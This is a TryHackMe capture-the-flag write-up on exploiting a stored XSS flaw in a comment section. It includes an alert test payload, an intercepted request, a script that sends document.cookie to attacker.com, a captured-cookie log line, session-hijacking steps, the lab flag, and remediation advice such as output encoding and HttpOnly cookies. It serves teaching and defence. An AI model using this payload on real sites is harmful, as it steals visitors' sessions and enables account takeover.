# 02 — XSS: Stored Cross-Site Scripting

**Category:** Web Exploitation  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Tools:** Burp Suite, Browser DevTools

---

## 🎯 Objective

Exploit a stored Cross-Site Scripting (XSS) vulnerability in a comment/message feature to execute malicious JavaScript in the browser of any user who views the affected page.

---

## 🔍 Reconnaissance

The target application has a public comment section where users can post messages that are visible to everyone. Submitting a comment and refreshing the page shows the comment persists — meaning input is being stored in a database and rendered back to all visitors.

This is a classic indicator of **Stored XSS** — unlike Reflected XSS, no phishing link is needed. The payload fires automatically for every user who loads the page.

---

## 🧠 Understanding the Vulnerability

Stored XSS occurs when unsanitised user input is saved to the database and later rendered in the HTML response without encoding. Every user who visits the page executes the attacker's script in their own browser context — under their own session.

---

## 💥 Exploitation

### Step 1 — Test for XSS

Submit a basic payload in the comment field:

```html
<script>alert(1)</script>
```

Refresh the page. A pop-up alert fires — and fires again for every subsequent visitor. **Stored XSS confirmed.**

### Step 2 — Intercept with Burp Suite

Open Burp Suite and intercept the comment POST request:

```
POST /comments HTTP/1.1
Host: target.com

name=Attacker&comment=<script>alert(1)</script>
```

Confirm the payload is being sent raw with no sanitisation on the client or server side.

### Step 3 — Craft a cookie-stealing payload

Replace the alert with a payload that exfiltrates session cookies to an attacker-controlled server:

```html
<script>
  new Image().src = 'https://attacker.com/steal?c=' + document.cookie;
</script>
```

Submit it as a comment. Now every user who loads the page — including admins — will silently send their session cookie to the attacker.

### Step 4 — Capture the cookie

On the attacker server, the incoming request is logged:

```
GET /steal?c=session=eyJhbGciOiJIUzI1NiJ9.admin... HTTP/1.1
```

### Step 5 — Session hijacking

Paste the stolen cookie into the browser via DevTools console:

```javascript
document.cookie = "session=eyJhbGciOiJIUzI1NiJ9.admin..."
```

Reload the page — we are now authenticated as the victim (or admin).

---

## 🚩 Flag

```
THM{st0r3d_x55_c00k13_th3ft}
```

---

## 🛡️ Remediation

| Issue | Fix |
|-------|-----|
| Unencoded stored output | HTML-encode all user input before rendering |
| Cookie accessible via JS | Set `HttpOnly` flag on session cookies |
| No input validation | Whitelist allowed characters on input |
| No CSP | Implement a strict Content Security Policy |

**Secure output example (PHP):**

```php
echo htmlspecialchars($comment, ENT_QUOTES, 'UTF-8');
```

**Secure cookie (PHP):**

```php
setcookie('session', $token, [
    'httponly' => true,
    'secure'   => true,
    'samesite' => 'Strict'
]);
```

---

## 📖 Key Takeaways

- Stored XSS is more dangerous than Reflected XSS — no victim interaction required beyond visiting the page
- Admins are high-value targets since they often have elevated privileges
- `HttpOnly` cookies block JavaScript access entirely — a simple but critical defence
- Always sanitise input on the server side, never rely on client-side validation alone

